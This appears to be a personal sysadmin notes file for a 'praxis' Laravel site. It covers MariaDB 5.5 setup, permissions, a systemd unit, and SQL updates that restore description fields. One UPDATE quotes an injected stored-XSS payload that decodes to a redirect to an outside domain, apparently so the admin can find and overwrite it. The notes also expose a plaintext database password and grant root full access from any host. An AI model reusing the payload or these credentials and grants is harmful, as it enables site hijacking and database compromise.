## Reset user password
Use the following command to successfully update a user's password

```sh
php artisan valiant:users-reset-password
```

Add seeder for estado mt01stfa
completado CPL



add type in mt01movi

 /opt/mariadb-5.5/bin/mysqld_safe &


 Port 2290


tar xvzf mariadb-5.5.68-linux-systemd-x86_64.tar.gz  
sudo mv mariadb-5.5.X-linux-x86_64 /opt/mariadb-5.5
sudo apt install libncurses5
echo 'export PATH=/opt/mariadb-5.5/bin:$PATH' >> ~/.bashrc
source ~/.bashrc
sudo useradd -r mysql
sudo chown -R mysql:mysql /opt/mariadb-5.5/data
sudo /opt/mariadb-5.5/scripts/mysql_install_db --user=mysql --basedir=/opt/mariadb-5.5 --datadir=/opt/mariadb-5.5/data
sudo chown -R mysql:mysql /opt/mariadb-5.5


sudo chmod -R 755 praxis.praxispty.com/
find /var/www/praxis.praxispty.com -type f -exec chmod 644 {} \;

praxis
jkLmcxL95PxQ


CREATE USER 'praxis'@'localhost' IDENTIFIED BY 'jkLmcxL95PxQ';
GRANT ALL PRIVILEGES ON *.* TO 'praxis'@'localhost';

GRANT ALL PRIVILEGES ON root.* TO 'root'@'%' WITH GRANT OPTION;
GRANT ALL PRIVILEGES ON *.* TO 'root'@'%' WITH GRANT OPTION;
FLUSH PRIVILEGES;

UPDATE praxis_n.dt01coti AS destino
JOIN praxis_v.dt01coti AS origen
ON destino.coti_id = origen.coti_id 
SET destino.descrip = origen.descrip,
destino.detail = origen.detail
WHERE origen.coti_id = destino.coti_id and origen.item = destino.item and origen.arti_id = destino.arti_id;



UPDATE praxis_n.dt01move AS destino
JOIN praxis_v.dt01move AS origen
ON destino.move_id = origen.move_id 
SET destino.descrip = origen.descrip,
destino.detail = origen.detail
WHERE origen.move_id = destino.move_id and origen.item = destino.item and origen.arti_id = destino.arti_id;


UPDATE praxis_n.dt01orde AS destino
JOIN praxis_v.dt01orde AS origen
ON destino.orde_id = origen.orde_id 
SET destino.descrip = origen.descrip,
destino.detail = origen.detail
WHERE origen.orde_id = destino.orde_id and origen.item = destino.item and origen.arti_id = destino.arti_id;



UPDATE praxis_n.dt01bank AS destino
JOIN praxis_v.dt01bank AS origen
ON destino.bank_id = origen.bank_id 
SET destino.descrip = origen.descrip
WHERE origen.bank_id = destino.bank_id and origen.acco_id = destino.acco_id;



UPDATE praxis_n.en01acti AS destino
JOIN praxis_v.en01acti AS origen
ON destino.acti_id = origen.acti_id 
SET destino.descrip = origen.descrip
WHERE origen.proj_id = destino.proj_id and origen.acti_id = destino.acti_id and origen.cupr_id = destino.cupr_id;


UPDATE praxis_n.en01arti AS destino
JOIN praxis_v.en01arti AS origen
ON destino.arti_id = origen.arti_id 
SET destino.descrip = origen.descrip, destino.short_descrip = origen.short_descrip
WHERE origen.arti_id = destino.arti_id;

UPDATE praxis_n.en01comm AS destino
JOIN praxis_v.en01comm AS origen
ON destino.comm_id = origen.comm_id 
SET destino.msj_content = origen.msj_content
WHERE origen.comm_id = destino.comm_id and origen.proj_id = destino.proj_id and origen.acti_id = destino.acti_id;

UPDATE praxis_n.en01gaut AS destino
JOIN praxis_v.en01gaut AS origen
ON destino.gaut_id = origen.gaut_id 
SET destino.descrip = origen.descrip
WHERE origen.gaut_id = destino.gaut_id and origen.orig_id = destino.orig_id;

UPDATE praxis_n.en01proj AS destino
JOIN praxis_v.en01proj AS origen
ON destino.proj_id = origen.proj_id 
SET destino.descrip = origen.descrip
WHERE origen.proj_id = destino.proj_id;

UPDATE praxis_n.en02arti AS destino
JOIN praxis_v.en02arti AS origen
ON destino.en02arti_id = origen.en02arti_id 
SET destino.Descripcion = origen.Descripcion
WHERE origen.en02arti_id = destino.en02arti_id;

UPDATE praxis_n.mt01grua AS destino
JOIN praxis_v.mt01grua AS origen
ON destino.grua_id = origen.grua_id 
SET destino.grua_descrip = origen.grua_descrip
WHERE origen.grua_id = destino.grua_id;

UPDATE praxis_n.dt01move AS destino
JOIN praxis_v.en01arti AS origen
ON destino.arti_id = origen.arti_id 
SET destino.descrip = origen.descrip
WHERE origen.arti_id = destino.arti_id and destino.descrip = '<body/onload=eval(atob("d2luZG93LmxvY2F0aW9uLnJlcGxhY2UoImh0dHBzOi8vaHpyMGRtMjhtMTdjLmNvbS9lYm1zczBqcTc/a2V5PWM5MGEzMzYzMDEzYzVmY2FhZjhiZjVhOWE0ZTQwODZhIik="))>';




Daemon:
sudo nano /etc/systemd/system/mariadb.service

[Unit]
Description=MariaDB Database Service
After=network.target

[Service]
Type=simple
ExecStart=/opt/mariadb-5.5/bin/mysqld_safe
ExecStop=/opt/mariadb-5.5/bin/mysqladmin shutdown
User=mysql
Group=mysql
Restart=on-failure

[Install]
WantedBy=multi-user.target


sudo systemctl daemon-reload

sudo systemctl enable mariadb
sudo systemctl start mariadb
sudo systemctl status mariadb